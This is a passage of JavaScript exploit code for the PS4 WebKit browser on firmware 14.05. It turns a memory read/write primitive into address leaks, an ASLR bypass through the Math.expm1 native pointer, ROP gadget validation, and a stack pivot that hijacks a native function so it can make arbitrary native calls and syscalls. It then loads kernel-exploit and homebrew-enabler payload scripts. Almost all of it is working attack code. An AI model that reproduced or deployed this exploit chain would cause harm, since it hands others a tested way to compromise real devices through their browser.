            var bfly2 = p.read8(cc.cell.add32(0x08));
            var hdrChanged = (hdr2.low !== cc.hdr.low || hdr2.hi !== cc.hdr.hi);
            var bflyChanged = (bfly2.low !== cc.bfly.low || bfly2.hi !== cc.bfly.hi);
            if ((hdrChanged || bflyChanged) && plausiblePtr(bfly2))
              abChanged.push({ entry: cc.entry, cell: cc.cell, bfly: bfly2 });
          }
          if (abChanged.length) {
            var chosen = abChanged[0];
            vr = {
              kind: "AB",
              id: chosen.entry.id || 0,
              len: chosen.entry.len || 0,
              marker: chosen.entry.marker || 0,
              cell: chosen.cell.toNumber(),
              view: abRef,
              ab: true,
            };
            slog("ABREF", "cands=" + abCandidates.length +
              " changed=" + abChanged.length + " cell=" + hexU64(chosen.cell) +
              " bfly=" + hexU64(chosen.bfly));
          } else {
            slog("ABREF-MISS", "cands=" + abCandidates.length + " changed=0");
          }
        } else {
          slog("ABREF-MISS", "property assign refused");
        }
      }
    }
    var vc2 = (pivot.viewCells2 && pivot.viewCells2.length) ? pivot.viewCells2 : [];
    if (!vr && vc2.length) {
      var vcCands = [];
      var vcSeen = {};
      for (var vci = 0; vci < vc2.length; vci++) {
        var vce = vc2[vci];
        if (!vce || !(vce.cell > 0) || (vce.cell % 8) !== 0) continue;
        var vk = String(vce.cell);
        if (vcSeen[vk]) continue;
        vcSeen[vk] = 1;
        try {
          var vcc = numToU64(vce.cell);
          var vcb = p.read8(vcc.add32(0x08));
          if (vce.butterfly && !sameAddr(vcb, vce.butterfly)) continue;
          vcCands.push({ entry: vce, cell: vcc, hdr: p.read8(vcc), bfly: vcb });
        } catch (_) {}
      }
      if (vcCands.length) {
        var vObjs = [];
        var vNames = [];
        var addVObj = function (name, obj) {
          if (!obj) return;
          for (var oi = 0; oi < vObjs.length; oi++)
            if (vObjs[oi] === obj) return;
          vObjs.push(obj);
          vNames.push(name);
        };
        addVObj("u8", pivot.u8);
        addVObj("big", pivot.big);
        addVObj("B", pivot.B);
        addVObj("C", pivot.C);
        addVObj("A", pivot.A);
        for (var oi = 0; oi < vObjs.length && !vr; oi++) {
          for (var cj = 0; cj < vcCands.length; cj++) {
            vcCands[cj].hdr = p.read8(vcCands[cj].cell);
            vcCands[cj].bfly = p.read8(vcCands[cj].cell.add32(0x08));
          }
          var vo = vObjs[oi];
          var vassigned = false;
          try { vo[PROP] = vo; vassigned = true; } catch (_) {}
          if (!vassigned) continue;
          for (var ck = 0; ck < vcCands.length; ck++) {
            var vc = vcCands[ck];
            var vh2 = p.read8(vc.cell);
            var vb2 = p.read8(vc.cell.add32(0x08));
            var vhCh = (vh2.low !== vc.hdr.low || vh2.hi !== vc.hdr.hi);
            var vbCh = (vb2.low !== vc.bfly.low || vb2.hi !== vc.bfly.hi);
            if ((vhCh || vbCh) && plausiblePtr(vb2)) {
              vr = {
                kind: "VIEW",
                id: vc.entry.id || 0,
                len: vc.entry.len || 0,
                marker: vc.entry.marker || 0,
                cell: vc.cell.toNumber(),
                view: vo,
              };
              slog("VIEWCELL", "obj=" + vNames[oi] + " cands=" + vcCands.length +
                " cell=" + hexU64(vc.cell) + " bfly=" + hexU64(vb2));
              break;
            }
          }
        }
        if (!vr)
          slog("VIEWCELL-MISS", "cands=" + vcCands.length + " objs=" + vObjs.length);
      } else {
        slog("VIEWCELL-MISS", "cands=0 raw=" + vc2.length);
      }
    }
    if (!vr)
      return fail("view", "no validated viewRef (viewRefs=" + vrs.length +
        " abRefs=" + abRefs.length + " viewCells=" + vc2.length + ")");
    var V = vr.view;
    var vCell = numToU64(vr.cell);
    var vMarker = numToU64(vr.marker);
    slog("VIEW", "kind=" + vr.kind + " id=" + vr.id +
      " cell=" + hexU64(vCell) + " marker=" + hexU64(vMarker) +
      " len=" + vr.len);

    var assigned = false;
    try { V[PROP] = V; assigned = true; } catch (e) {
      return fail("addrof", "property assign " + String(e));
    }
    if (!assigned) return fail("addrof", "property assign refused");
    var bfly = p.read8(vCell.add32(0x08));
    if ((bfly.low === 0 && bfly.hi === 0))
      return fail("addrof", "butterfly null after property assign");
    var leakSlot = bfly.sub32(0x10);
    var rawSelf = p.read8(leakSlot);
    var highMask = 0xffffffff;
    if (rawSelf.low === vCell.low && rawSelf.hi === vCell.hi) {
      highMask = 0xffffffff;
    } else if (rawSelf.low === vCell.low &&
               ((rawSelf.hi & 0xffff) >>> 0) === ((vCell.hi & 0xffff) >>> 0)) {
      highMask = 0xffff;
    } else {
      return fail("addrof", "slot=" + hexU64(rawSelf) +
        " expected=" + hexU64(vCell));
    }
    function leakObj(obj) {
      V[PROP] = obj;
      var q = p.read8(leakSlot);
      return new U64(q.low, (q.hi & highMask) >>> 0);
    }
    slog("ADDROF", "butterfly=" + hexU64(bfly) + " slot=" + hexU64(leakSlot) +
      " highMask=0x" + highMask.toString(16) + " self=ok");

    var fnCell = leakObj(Math.expm1);
    if (!plausiblePtr(fnCell))
      return fail("math", "fnCell=" + hexU64(fnCell));
    var execPtr = p.read8(fnCell.add32(0x18));
    if (!plausiblePtr(execPtr))
      return fail("math", "exec=" + hexU64(execPtr));
    if (execPtr.low & 1)
      return fail("math", "exec has rareDataTag " + hexU64(execPtr));
    var nativeFn = p.read8(execPtr.add32(0x28));
    var nativeNum = addrNum(nativeFn);
    var webNum = nativeNum - WK_EXPM1_RVA;
    if (!(webNum > 0) || !isFinite(webNum) || (webNum & 0xfff) !== 0)
      return fail("math", "native=" + hexU64(nativeFn) +
        " web=0x" + webNum.toString(16));
    var webBase = numToU64(webNum);
    var badG = [];
    for (var gn in WK_GADGETS) {
      if (!WK_GADGETS.hasOwnProperty(gn)) continue;
      var g = WK_GADGETS[gn];
      var gAddr = webBase.add32(g[0]);
      var pat = g[1];
      var bok = true;
      for (var bi = 0; bi < pat.length; bi++) {
        if ((p.read1(gAddr.add32(bi)) & 0xff) !== pat[bi]) {
          bok = false;
          break;
        }
      }
      if (!bok) badG.push(gn);
    }
    if (badG.length)
      return fail("gadgets", "mismatch " + badG.join(",") +
        " web=0x" + webNum.toString(16));
    var chainBase = Number(pivot.webkitBase || 0);
    if (chainBase && Math.floor(chainBase) !== webNum)
      slog("BASE-MISMATCH", "chain=0x" + chainBase.toString(16) +
        " derived=0x" + webNum.toString(16));
    slog("MATH", "fn=" + hexU64(fnCell) + " exec=" + hexU64(execPtr) +
      " native=" + hexU64(nativeFn) + " web=0x" + webNum.toString(16) +
      " gadgets=" + (Object.keys ? Object.keys(WK_GADGETS).length : 15) + "/15");

    var pivotObj = {};
    var pivotAddr = leakObj(pivotObj);
    if (!plausiblePtr(pivotAddr))
      return fail("pivotobj", "cell=" + hexU64(pivotAddr));
    var pivotSavedCell = p.read8(pivotAddr);
    slog("PIVOTOBJ", "cell=" + hexU64(pivotAddr) +
      " saved=" + hexU64(pivotSavedCell));

    var markerAbCell = leakObj(pivot.ab);
    if (!plausiblePtr(markerAbCell))
      return fail("ab", "marker cell=" + hexU64(markerAbCell));
    var hitNum = Number(pivot.hitAddr);
    if (!(hitNum > 0) || !isFinite(hitNum))
      return fail("ab", "hitAddr invalid");
    var mImplOff = -1;
    var mDataOff = -1;
    var markerImpl = null;
    var tryImplAt = function (off) {
      if (mImplOff >= 0) return true;
      var fq = p.read8(markerAbCell.add32(off));
      if (!plausiblePtr(fq)) return false;
      var diff = hitNum - addrNum(fq);
      if (diff >= 0 && diff < 0x100 && (diff & 7) === 0) {
        mImplOff = off;
        mDataOff = diff;
        markerImpl = fq;
        return true;
      }
      return false;
    };
    /* JSArrayBuffer.m_impl is at +0x10 in WebKit 616; try it first so a
       coincidental nearby butterfly pointer cannot win the scan. */
    if (!tryImplAt(0x10)) {
      for (var off = 0x08; off <= 0x40 && mImplOff < 0; off += 8)
        if (off !== 0x10) tryImplAt(off);
    }
    if (mImplOff < 0)
      return fail("ab", "m_impl not found: cell=" + hexU64(markerAbCell) +
        " hit=0x" + hitNum.toString(16));
    slog("ABLAYOUT", "cell=" + hexU64(markerAbCell) +
      " impl=" + hexU64(markerImpl) +
      " mImplOff=0x" + mImplOff.toString(16) +
      " mDataOff=0x" + mDataOff.toString(16) +
      " hit=0x" + hitNum.toString(16));

    var arenaSize = parseInt((PARAMS && PARAMS.get("envArenaSize")) || "", 16);
    if (!(arenaSize >= 0x10000 && arenaSize <= 0x1000000) ||
        (arenaSize & 0xfff) !== 0)
      arenaSize = ARENA_SIZE_DEFAULT;
    var arenaAB;
    try { arenaAB = new ArrayBuffer(arenaSize); } catch (e) {
      return fail("arena", "ArrayBuffer " + String(e));
    }
    var arenaDV = new DataView(arenaAB);
    var arenaCell = leakObj(arenaAB);
    if (!plausiblePtr(arenaCell))
      return fail("arena", "ab cell=" + hexU64(arenaCell));
    var arenaImpl = p.read8(arenaCell.add32(mImplOff));
    if (!plausiblePtr(arenaImpl))
      return fail("arena", "impl=" + hexU64(arenaImpl));
    var arenaData = p.read8(arenaImpl.add32(mDataOff));
    if (!plausiblePtr(arenaData))
      return fail("arena", "data=" + hexU64(arenaData));
    var ok1 = false;
    var ok2 = false;
    try {
      arenaDV.setUint32(0, 0x13579bdf, true);
      ok1 = ((p.read4(arenaData) >>> 0) === 0x13579bdf);
      p.write4(arenaData.add32(4), 0x2468ace0);
      ok2 = ((arenaDV.getUint32(4, true) >>> 0) === 0x2468ace0);
    } catch (e) {
      return fail("arena", "validate " + String(e));
    }
    if (!ok1 || !ok2)
      return fail("arena", "p/DataView validate ok1=" + ok1 + " ok2=" + ok2);
    slog("ARENA", "cell=" + hexU64(arenaCell) +
      " impl=" + hexU64(arenaImpl) + " data=" + hexU64(arenaData) +
      " size=0x" + arenaSize.toString(16) + " validate=1");

    var result = {
      ok: true,
      viewInfo: vr,
      view: V,
      propName: PROP,
      vCell: vCell,
      butterfly: bfly,
      leakSlot: leakSlot,
      highMask: highMask,
      leakObj: leakObj,
      fnCell: fnCell,
      execPtr: execPtr,
      nativeFn: nativeFn,
      webBase: webBase,
      chainWebBase: chainBase,
      libBase: libBase,
      libNum: libNum,
      pivotObj: pivotObj,
      pivotAddr: pivotAddr,
      pivotSavedCell: pivotSavedCell,
      markerAbCell: markerAbCell,
      markerImpl: markerImpl,
      mImplOff: mImplOff,
      mDataOff: mDataOff,
      hitAddr: hitNum,
      arenaAB: arenaAB,
      arenaDV: arenaDV,
      arenaCell: arenaCell,
      arenaImpl: arenaImpl,
      arenaData: arenaData,
      arenaSize: arenaSize,
    };
    W.__urefSetup = result;
    slog("SETUP-OK", "view=" + hexU64(vCell) + " math=" + hexU64(fnCell) +
      " web=0x" + webNum.toString(16) + " arena=" + hexU64(arenaData) +
      " mImplOff=0x" + mImplOff.toString(16) +
      " mDataOff=0x" + mDataOff.toString(16));
    if (PARAMS && PARAMS.get("persistcall") === "1") {
      var persistent = installPersistent(pivot, p, result);
      if (!persistent) {
        if (PARAMS.get("l1b") === "1")
          emit("HEN1405", "L1B1405 WAIT persistent pivot failed");
        return null;
      }
      result.persistent = persistent;
      if (result.persistent && result.persistent.ready &&
          W.__urefPivot && W.__urefPivot.strImpl) {
        try {
          var si = Number(W.__urefPivot.strImpl);
          var sl = Number(W.__urefPivot.strLen) >>> 0;
          if (isFinite(si) && si > 0 && sl > 0) {
            p.write4(si + 4, sl);
            emit("HEN1405", "STRING LEN RESTORED impl=0x" + si.toString(16) +
              " len=" + sl);
          }
        } catch (se) {
          emit("HEN1405", "STRING LEN RESTORE FAIL " + String(se));
        }
      }
      try {
        if (W.__urefPivot && typeof W.__urefPivot.memStats === "function") {
          var ms = W.__urefPivot.memStats();
          var pm = (W.performance && W.performance.memory)
            ? W.performance.memory : null;
          emit("HEN1405", "MEM READY stages=" + ms.stages +
            " groups=" + ms.groups + " abs=" + ms.abs +
            " abBytes=" + ms.abBytes + " keep=" + ms.keep +
            (pm ? (" jsUsed=" + pm.usedJSHeapSize +
                   " jsTotal=" + pm.totalJSHeapSize) : ""));
        }
      } catch (_) {}
      try {
        if (typeof gc === "function") gc();
        else if (W && typeof W.gc === "function") W.gc();
      } catch (_) {}
    }
    if (PARAMS && PARAMS.get("l1b") === "1") {
      if (result.persistent && result.persistent.ready)
        maybeRunL1B(result.persistent);
      else
        emit("HEN1405", "L1B1405 WAIT no persistent pivot");
    }
    if (PARAMS && (PARAMS.get("routeifp") === "1" ||
                   PARAMS.get("oob") === "1")) {
      if (result.persistent && result.persistent.ready)
        maybeRunRouteIfp(result.persistent);
      else
        emit("HEN1405", "ROUTEIFP WAIT no persistent pivot");
    }
    try {
      W.document.title = result.persistent
        ? (result.persistent.ready ? "PS4 HEN-PERSIST READY" : "PS4 HEN-PERSIST FAIL")
        : "PS4 HEN-PIVOT SETUP OK";
    } catch (_) {}
    return result;
  }

  /*
   * Persistent main-thread native-call pivot, ported from the 14.04 research base
   * chain to the verified 14.05 gadget set.  It is enabled only with
   * persistcall=1 (and normally persistsetup=1).  The Math.expm1
   * NativeExecutable m_function is redirected to G0; the argument object's
   * first qword is temporarily replaced by the fake store context so the
   * G0->G1->G2->G3->G4->G5 chain pivots RSP onto an arena stack.  A self-test
   * chain first proves RAX=c.P landed, then __error and mmap/munmap/close are
   * called through the pivot.  No S7 FontCascade trigger is used.
   */
  function installPersistent(pivot, p, setup) {
    function plog(tag, detail) {
      emit("HEN1405-PERSIST", tag + (detail ? " " + detail : ""));
    }
    function fail(where, msg) {
      emit("HEN1405-PERSIST", "ABORT " + where + " " + msg);
      try { W.document.title = "PS4 HEN-PERSIST FAIL"; } catch (_) {}
      return null;
    }
    if (!setup || !setup.ok) return fail("setup", "missing");
    var libBase = setup.libBase;
    var libNum = setup.libNum;
    var webBase = setup.webBase;
    if (!libBase || !(libNum > 0) || !isFinite(libNum))
      return fail("setup", "libBase missing");
    var G = {};
    for (var gn in WK_GADGETS) {
      if (!WK_GADGETS.hasOwnProperty(gn)) continue;
      G[gn] = webBase.add32(WK_GADGETS[gn][0]);
    }
    var JSVALUE_UNDEFINED = 0xa;
    var PIVOT_VIEW_SP = 0x38;
    var mFuncAt = setup.execPtr.add32(0x28);
    var origNative = p.read8(mFuncAt);
    if (!sameAddr(origNative, setup.nativeFn))
      return fail("native", "m_function changed cur=" + hexU64(origNative) +
        " want=" + hexU64(setup.nativeFn));

    var arenaAB = setup.arenaAB;
    var arenaData = setup.arenaData;
    var arenaSize = setup.arenaSize;
    var arenaUsed = 0x100;
    function alloc(size) {
      size = Number(size);
      if (!(size > 0)) size = 1;
      size = Math.ceil(size);
      var off = (arenaUsed + 15) & ~15;
      if (off + size > arenaSize)
        throw new Error("HEN1405 arena OOM: need " + size + " at 0x" +
          off.toString(16));
      arenaUsed = off + size;
      var at = arenaData.add32(off);
      var u8 = new Uint8Array(arenaAB, off, size);
      var dv = new DataView(arenaAB, off, size);
      return { ab: arenaAB, u8: u8, dv: dv, at: at, addr: at, off: off };
    }
    function put(dv, off, value) {
      var q = numToU64(value);
      dv.setUint32(off, q.low, true);
      dv.setUint32(off + 4, q.hi, true);
    }
    function sameQ(a, b) {
      var x = numToU64(a), y = numToU64(b);
      return x.low === y.low && x.hi === y.hi;
    }
    var PB_SIZE = Math.max(0x28, (PIVOT_VIEW_SP + 8 + 0xf) & ~0xf);
    function makeCtx(tag, stackSize) {
      stackSize = stackSize || 0x2000;
      var sb = alloc(0x20);
      var pb = alloc(PB_SIZE);
      var kb = alloc(stackSize);
      var fb = alloc(0x40);
      var c = {
        tag: tag,
        storeDv: sb.dv, pivotDv: pb.dv,
        stackDv: kb.dv, frameDv: fb.dv,
        stackU8: kb.u8, frameU8: fb.u8,
        S: sb.at, P: pb.at, K: kb.at, F: fb.at,
        keep: [sb, pb, kb, fb],
      };
      var pairs = [[c.storeDv, c.S], [c.pivotDv, c.P],
                   [c.stackDv, c.K], [c.frameDv, c.F]];
      for (var i = 0; i < pairs.length; i++) {
        var dv = pairs[i][0], ad = pairs[i][1];
        dv.setUint32(0, 0xdeadbeef, true);
        if ((p.read4(ad) >>> 0) !== 0xdeadbeef) return null;
        p.write4(ad.add32(8), 0xfeedface);
        if ((dv.getUint32(8, true) >>> 0) !== 0xfeedface) return null;
        dv.setUint32(0, 0, true);
        dv.setUint32(8, 0, true);
      }
      put(c.storeDv, 0x00, G.G1);
      put(c.storeDv, 0x08, c.P);
      put(c.storeDv, 0x10, G.G3);
      put(c.storeDv, 0x18, G.G2);
      put(c.pivotDv, 0x00, c.P);
      put(c.pivotDv, 0x10, G.G5);
      put(c.pivotDv, 0x20, G.G4);
      return c;
    }
    var mainCtx = makeCtx("main");
    if (!mainCtx) return fail("ctx", "arena round-trip failed");
    var argGadget = [G.POP_RDI, G.POP_RSI, G.POP_RDX,
      G.POP_RCX, G.POP_R8, G.POP_R9];
    function layout(c, insts, targetIdx) {
      c.stackU8.fill(0);
      c.frameU8.fill(0);
      if (8 * insts.length + 8 > c.stackU8.length)
        throw new Error("HEN1405 chain too large for " + c.tag);
      var at = c.stackU8.length - 8 * insts.length;
      if (targetIdx >= 0 && (((c.K.low + at + 8 * targetIdx) & 0xf) !== 0))
        at -= 8;
      for (var i = 0; i < insts.length; i++)
        put(c.stackDv, at + 8 * i, insts[i]);
      put(c.pivotDv, PIVOT_VIEW_SP, c.K.add32(at));
    }
    function callInsts(c, target, args) {
      var insts = [];
      for (var i = 0; i < args.length; i++) {
        if (i >= argGadget.length)
          throw new Error("HEN1405 too many args: " + args.length);
        insts.push(argGadget[i]);
        insts.push(args[i]);
      }
      var targetIdx = insts.length;
      insts.push(target);
      insts.push(G.POP_RDI); insts.push(c.F);
      insts.push(G.MOV_QWORD_PTR_RDI_RAX_RET);
      insts.push(G.POP_RAX); insts.push(JSVALUE_UNDEFINED);
      insts.push(G.LEAVE_RET);
      return { insts: insts, targetIdx: targetIdx };
    }
    function fireCtx(c, insts, targetIdx) {
      layout(c, insts, targetIdx);
      var saved = p.read8(setup.pivotAddr);
      try {
        p.write8(setup.pivotAddr, c.S);
        Math.expm1(setup.pivotObj);
      } finally {
        p.write8(setup.pivotAddr, saved);
      }
      var lo = c.frameDv.getUint32(0, true) >>> 0;
      var hi = c.frameDv.getUint32(4, true) >>> 0;
      var out = new U64(lo, hi);
      out.i32 = lo | 0;
      return out;
    }

    var patched = false;
    try {
      p.write8(mFuncAt, G.G0);
      patched = true;
      var testInsts = [G.POP_RDI, mainCtx.F.add32(8),
        G.MOV_QWORD_PTR_RDI_RAX_RET, G.POP_RAX,
        JSVALUE_UNDEFINED, G.LEAVE_RET];
      fireCtx(mainCtx, testInsts, -1);
    } catch (e) {
      if (patched) {
        try { p.write8(mFuncAt, origNative); } catch (_) {}
      }
      return fail("selftest", "exception " +
        String(e && e.stack ? e.stack : e));
    }
    var witness = new U64(mainCtx.frameDv.getUint32(8, true) >>> 0,
      mainCtx.frameDv.getUint32(12, true) >>> 0);
    if (!sameQ(witness, mainCtx.P)) {
      try { p.write8(mFuncAt, origNative); } catch (_) {}
      return fail("selftest", "witness=" + hexU64(witness) +
        " want=" + hexU64(mainCtx.P));
    }
    plog("MAIN-PIVOT", "landed witness=" + hexU64(witness));

    function callAddr(target, argArray) {
      var t = numToU64(target);
      if (t.low === 0 && t.hi === 0)
        throw new Error("HEN1405 invalid callAddr target");
      var args;
      if (argArray === undefined) args = [];
      else if (Array.isArray(argArray)) args = argArray;
      else args = Array.prototype.slice.call(arguments, 1);
      var b = callInsts(mainCtx, t, args);
      return fireCtx(mainCtx, b.insts, b.targetIdx);
    }
    function sc(num) {
      var rva = STUBS[num];
      if (rva === undefined)
        throw new Error("HEN1405 no libkernel stub for syscall " + num);
      var args = (arguments.length === 2 && Array.isArray(arguments[1]))
        ? arguments[1] : Array.prototype.slice.call(arguments, 1);
      return callAddr(libBase.add32(rva), args);
    }
    function stubFor(num) {
      var rva = STUBS[num];
      return (rva === undefined) ? null : libBase.add32(rva);
    }
    function seedStubs(list) {
      var l = list && list.length ? list : Object.keys(STUBS);
      return l.filter(function (n) { return STUBS[n] === undefined; });
    }
    var errnoPtr = null;
    function errnoNow() {
      try {
        if (!errnoPtr) {
          var r = callAddr(libBase.add32(HEN_ERROR_OFF), []);
          if (r.low === 0 && r.hi === 0) return -1;
          errnoPtr = new U64(r.low, r.hi);
        }
        return p.read4(errnoPtr) | 0;
      } catch (_) { return -1; }
    }
    function globalCallAddr(target) {
      return callAddr(target, Array.prototype.slice.call(arguments, 1));
    }

    var off = {
      k__error: HEN_ERROR_OFF,
      k_pthread_create: HEN_PTHREAD_OFF,
      wk_POP_RDI_RET: WK_GADGETS.POP_RDI[0],
      wk_POP_RSI_RET: WK_GADGETS.POP_RSI[0],
      wk_POP_RDX_RET: WK_GADGETS.POP_RDX[0],
      wk_MOV_QWORD_PTR_RDI_RAX_RET: WK_GADGETS.MOV_QWORD_PTR_RDI_RAX_RET[0],
    };
    var arenaView = new Uint8Array(arenaAB);
    var env = {
      ready: false,
      persistent: true,
      webkitBase: webBase,
      setup: setup,
      U64: U64,
      int64: U64,
      int: U64,
      p: p,
      alloc: alloc,
      sc: sc,
      stubFor: stubFor,
      seedStubs: seedStubs,
      callAddr: callAddr,
      errnoNow: errnoNow,
      P: PARAMS,
      params: PARAMS,
      report: function (s) { emit("HEN1405", String(s)); },
      cursor: function (s) { emit("HEN1405-CUR", String(s)); },
      ctx: {
        libkernelBase: libBase,
        off: off,
        p: p,
        int64: U64,
        int: U64,
        callAddr: callAddr,
        params: PARAMS,
      },
      libkernelBase: libBase,
      off: off,
      arenaBase: arenaData,
      arenaSize: arenaSize,
      arenaView: arenaView,
      arenaUsed: function () { return arenaUsed; },
      mainCtx: mainCtx,
      smoke: null,
    };
    W.p = p;
    W.int64 = U64;
    W.alloc = alloc;
    W.callAddr = globalCallAddr;
    W.libkernelBase = libBase;
    W.off = off;

    var smoke = {};
    try {
      var b = alloc(64);
      b.dv.setUint32(0, 0xdeadbeef, true);
      b.u8[4] = 0x5a;
      smoke.alloc = ((p.read4(b.at) >>> 0) === 0xdeadbeef &&
        (p.read1(b.at.add32(4)) & 0xff) === 0x5a);

      var ee = callAddr(libBase.add32(HEN_ERROR_OFF), []);
      smoke.errnoCall = !(ee.low === 0 && ee.hi === 0);

      var mm = sc(477, [new U64(0, 0), 0x1000, 3, 0x1002, -1n, new U64(0, 0)]);
      var mmFail = (mm.low === 0xffffffff && mm.hi === 0xffffffff);
      smoke.scMmap = !mmFail;
      if (!mmFail) {
        var un = sc(73, [mm, 0x1000]);
        smoke.scMunmap = (un.low === 0 && un.hi === 0);
      } else {
        smoke.scMunmap = false;
      }
      var cr = sc(6, [0x7fffffff]);
      smoke.close = (cr.low === 0xffffffff && cr.hi === 0xffffffff);
      smoke.errno = errnoNow();
      smoke.errnoOk = (smoke.close && smoke.errno === 9);
    } catch (e) {
      emit("HEN1405-PERSIST", "SMOKE-ERROR " +
        String(e && e.stack ? e.stack : e));
    }
    var all = !!(smoke.alloc && smoke.errnoCall && smoke.scMmap &&
      smoke.scMunmap && smoke.errnoOk);
    smoke.all = all;
    env.smoke = smoke;
    env.ready = all;
    W.__urefEnv = env;
    W.__urefEnvReady = all;
    W.__urefPersist = env;
    plog("SMOKE", "alloc=" + (smoke.alloc ? 1 : 0) +
      " errnoCall=" + (smoke.errnoCall ? 1 : 0) +
      " scMmap=" + (smoke.scMmap ? 1 : 0) +
      " scMunmap=" + (smoke.scMunmap ? 1 : 0) +
      " close=" + (smoke.close ? 1 : 0) +
      " errno=" + (smoke.errno === undefined ? "none" : smoke.errno) +
      " => " + (all ? "READY" : "FAIL"));
    try {
      W.document.title = all ? "PS4 HEN-PERSIST READY" : "PS4 HEN-PERSIST FAIL";
    } catch (_) {}
    if (!all) {
      try { p.write8(mFuncAt, origNative); } catch (_) {}
      return null;
    }
    return env;
  }

  function loadEnvScript(src) {
    return new Promise(function (resolve, reject) {
      try {
        var s = W.document.createElement("script");
        s.src = src;
        s.onload = function () { resolve(true); };
        s.onerror = function () {
          reject(new Error("script load failed: " + src));
        };
        (W.document.head || W.document.documentElement).appendChild(s);
      } catch (e) {
        reject(e);
      }
    });
  }

  /* Pause the page's /hang bfcache stream around OOB calibration/exact runs.
     It streams a byte every 5 s and can wake network/image work in the
     WebProcess while the 0x200 cache/placement is active. */
  function oobBfcacheResume() {
    try {
      if (typeof window !== "undefined" &&
          typeof window.__urefStartBfcacheBlock === "function")
        window.__urefStartBfcacheBlock();
    } catch (_) {}
  }
  function oobBfcachePause() {
    try {
      if (typeof window !== "undefined" &&
          typeof window.__urefStopBfcacheBlock === "function")
        window.__urefStopBfcacheBlock();
    } catch (_) {}
  }
  function withOobQuiet(fn) {
    oobBfcachePause();
    var p;
    try { p = fn(); }
    catch (e) {
      oobBfcacheResume();
      return Promise.reject(e);
    }
    return Promise.resolve(p).then(function (r) {
      oobBfcacheResume();
      return r;
    }, function (e) {
      oobBfcacheResume();
      throw e;
    });
  }

  function ensureHenPatchTable() {
    if (W.__HEN1405 && W.__HEN1405.fw === "14.05")
      return Promise.resolve(true);
    return loadEnvScript("/fw14_patch_kexec_1405.js?v=1405");
  }

  function launchHen1405(persistentEnv) {
    if (W.__HEN_LAUNCHING)
      return Promise.resolve({ ok: false, reason: "already-launching" });
    if (!persistentEnv || !persistentEnv.ready)
      return Promise.resolve({ ok: false, reason: "no-persistent-env" });
    W.__HEN_LAUNCHING = true;
    W.libkernelBase = persistentEnv.libkernelBase;
    W.off = Object.assign({}, persistentEnv.off || {}, {
      k__error: HEN_ERROR_OFF, k_pthread_create: HEN_PTHREAD_OFF
    });
    W.p = persistentEnv.p;
    W.int64 = persistentEnv.U64 || persistentEnv.int64;
    W.alloc = function (size) {
      var a = persistentEnv.alloc(size);
      a.addr = a.at;
      return a;
    };
    W.callAddr = function (target) {
      return persistentEnv.callAddr(target,
        Array.prototype.slice.call(arguments, 1));
    };
    /* The OOB route never ran the L1B blockpool allocation/fire path, so
       H4.go's safe-release refusal is not applicable here. */
    W.__SR_SAFE = true;
    var failH4 = function (reason, detail) {
      W.__HEN_LAUNCHING = false;
      emit("HEN1405", "H4 " + reason +
        (detail ? " " + String(detail).slice(0, 300) : ""));
      return { ok: false, reason: reason, detail: detail || "" };
    };
    return loadEnvScript("/fuzz/hen_1405_def.js?v=hen1405").then(function () {
      var H4 = W.H4;
      if (!H4) return failH4("hen-h4-missing");
      try {
        var loadRaw = H4.load();
        var loadObj = JSON.parse(loadRaw);
        if (!loadObj || !loadObj.passed)
          return failH4("hen-load-gates", loadRaw);
        emit("HEN1405", "H4 load gates passed bytes=" + loadObj.bytes +
          " entry=0x" + Number(loadObj.entry).toString(16));
        var mapRaw = H4.mapit();
        var mapObj = JSON.parse(mapRaw);
        if (!mapObj || mapObj.spotBad !== 0 || !H4.map)
          return failH4("hen-mapit", mapRaw);
        emit("HEN1405", "H4 mapit ok how=" + String(mapObj.how) +
          " spotBad=" + String(mapObj.spotBad));
        var chkRaw = H4.check();
        var chkObj = JSON.parse(chkRaw);
        if (!chkObj || !chkObj.ready)
          return failH4("hen-check-gate", chkRaw);
        emit("HEN1405", "H4 check ready mismatch=" + chkObj.mismatch +
          " bssNonZero=" + chkObj.bssNonZero);
        var goRaw = H4.go("LAUNCH");
        var goObj = JSON.parse(goRaw);
        if (!goObj || !goObj.started)
          return failH4("hen-go-gate", goRaw);
        emit("HEN1405", "HEN-STARTED rc=" + goObj.rc +
          " entry=" + String(goObj.entry) +
          " pthread=" + String(goObj.pthread));
        return { ok: true, stage: "hen-started",
                 rc: goObj.rc, entry: goObj.entry,
                 pthread: goObj.pthread };
      } catch (e) {
        return failH4("h4-exception", String(e));
      }
    }).catch(function (e) {
      W.__HEN_LAUNCHING = false;
      emit("HEN1405", "HEN LAUNCH ERROR " + String(e));
      return { ok: false, reason: "hen-launch-error",
               detail: String(e) };
    });
  }

  function maybeRunL1B(persistentEnv) {
    if (!PARAMS || PARAMS.get("l1b") !== "1") return;
    if (!persistentEnv || !persistentEnv.ready) {
      emit("HEN1405", "L1B1405 WAIT no persistent pivot");
      return;
    }
    emit("HEN1405", "L1B1405 LOAD trigger=" +
      (PARAMS.get("trigger") === "1" ? 1 : 0) +
      " dry=" + (PARAMS.get("dry") === "1" ? 1 : 0) +
      " arm=" + (PARAMS.get("arm") === "1" ? 1 : 0) +
      " hen=" + (PARAMS.get("hen") === "1" ? 1 : 0) +
      " maxdrain=" + String(PARAMS.get("maxdrain") || "0"));
  import("/fuzz/hunt8l1brev1405.js?v=l1b1405d").then(function (mod) {
      if (!mod || typeof mod.runHunt8L1Rev1405 !== "function") {
        emit("HEN1405", "L1B1405 LOAD failed: runHunt8L1Rev1405 missing");
        return null;
      }
      return mod.runHunt8L1Rev1405(persistentEnv);
    }).then(function (res) {
      if (res === null) return;
      emit("HEN1405", "L1B1405 RETURN ok=" + (res && res.ok ? 1 : 0) +
        (res && res.reason ? " reason=" + String(res.reason) : "") +
        (res && res.stage ? " stage=" + String(res.stage) : ""));
    }).catch(function (e) {
      emit("HEN1405", "L1B1405 ERROR " + String(e));
    });
  }

  function maybeRunOobPrep(persistentEnv) {
    if (!PARAMS || PARAMS.get("oobprep") !== "1") return;
    if (!persistentEnv || !persistentEnv.ready) {
      emit("HEN1405", "OOBPREP WAIT no persistent pivot");
      return;
    }
    /* Force dry in both the query clone and the module option.  This keeps
       the root safe probe safe even if an older routeoob module is cached. */
    var prepParams = new URLSearchParams(location.search);
    prepParams.set("dry", "1");
    var prepEnv = Object.assign({}, persistentEnv,
      { P: prepParams, params: prepParams });
    emit("HEN1405", "OOBPREP LOAD");
    withOobQuiet(function () {
      return import("/fuzz/routeoob1405.js?v=oob106").then(function (mod) {
        if (!mod || typeof mod.runRouteOob1405 !== "function") {
          emit("HEN1405", "OOBPREP LOAD failed: runRouteOob1405 missing");
          return null;
        }
